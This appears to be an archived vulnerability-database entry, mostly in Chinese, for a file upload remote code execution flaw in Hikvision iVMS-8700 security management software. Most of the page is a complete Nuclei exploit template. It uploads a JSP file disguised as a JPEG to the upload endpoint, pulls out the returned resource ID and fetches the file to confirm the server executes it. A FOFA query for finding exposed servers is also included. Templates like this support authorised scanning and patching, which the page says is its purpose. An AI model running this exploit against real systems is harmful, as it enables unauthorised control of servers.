---
title: 'hikvision-ivms-file-upload-rce: Hikvision iVMS-8700 - File Upload Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: Hikvision iVMS-8700
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-rce.yaml
biupoc_url: https://poc.biu.life/ti/lfWglivsJ0_6icl-rAFHHtT7tr0zIWFJXfAde_n83RROkIbue0atc9gMjzVZiMw5_bHuDN9bEqBonyNRs4VJoxrgRcNLx-Tzr99pWLsbD_cuvvjAgfE4QTEs4UNT1w9m8eL96g
references:
- https://s4e.io/tools/hikvision-ivms-8700-remote-code-execution
- https://github.com/projectdiscovery/nuclei-templates/issues/7535
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-rce.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
---

# hikvision-ivms-file-upload-rce: Hikvision iVMS-8700 - File Upload Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lfWglivsJ0_6icl-rAFHHtT7tr0zIWFJXfAde_n83RROkIbue0atc9gMjzVZiMw5_bHuDN9bEqBonyNRs4VJoxrgRcNLx-Tzr99pWLsbD_cuvvjAgfE4QTEs4UNT1w9m8eL96g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hikvision iVMS-8700
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Arbitrary file upload vulnerability in HIKVISION iVMS-8700 Integrated Security Management Platform Software allows attackers to upload and execute malicious files, leading to potential unauthorized server control.

## PoC

```yaml
id: hikvision-ivms-file-upload-rce

info:
  name: Hikvision iVMS-8700 - File Upload Remote Code Execution
  author: brucelsone
  severity: critical
  description: |
    Arbitrary file upload vulnerability in HIKVISION iVMS-8700 Integrated Security Management Platform Software allows attackers to upload and execute malicious files, leading to potential unauthorized server control.
  reference:
    - https://www.wangan.com/p/11v754aceadb994f
    - https://cn-sec.com/archives/1828326.html
  metadata:
    max-request: 2
    fofa-query: icon_hash="-911494769"
  tags: hikvision,ivms,fileupload,rce,intrusive,vuln
variables:
  str1: '{{rand_base(6)}}'
  str2: '{{rand_base(6)}}'
  str3: '<%out.print("{{str2}}");%>'

http:
  - raw:
      - |
        POST /eps/resourceOperations/upload.action HTTP/1.1
        Host: {{Hostname}}
        User-Agent: MicroMessenger
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryTJyhtTNqdMNLZLhj

        ------WebKitFormBoundaryTJyhtTNqdMNLZLhj
        Content-Disposition: form-data; name="fileUploader";filename="{{str1}}.jsp"
        Content-Type: image/jpeg

        {{str3}}
        ------WebKitFormBoundaryTJyhtTNqdMNLZLhj--
      - |
        GET /eps/upload/{{res_id}}.jsp HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: json
        name: res_id
        json:
          - ".data.resourceUuid"
        internal: true
    matchers:
      - type: dsl
        dsl:
          - body_2 == str2
# digest: 4a0a0047304502207d0d0963a7b1ab4ee44a99282d84d9338054c011acba28ec0276c6a76fa900c2022100dafd2ab8593aa6bbc70cb2ee2b1306056096035c1de149ba9289d92bef4e590c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hikvision-ivms-file-upload-rce-hikvision-ivms-8700-file-upload-remote-code-execution.yaml`](../../pocs/2025/2025_hikvision-ivms-file-upload-rce-hikvision-ivms-8700-file-upload-remote-code-execution.yaml)


## 参考链接

- https://s4e.io/tools/hikvision-ivms-8700-remote-code-execution
- https://github.com/projectdiscovery/nuclei-templates/issues/7535
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-ivms-file-upload-rce.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
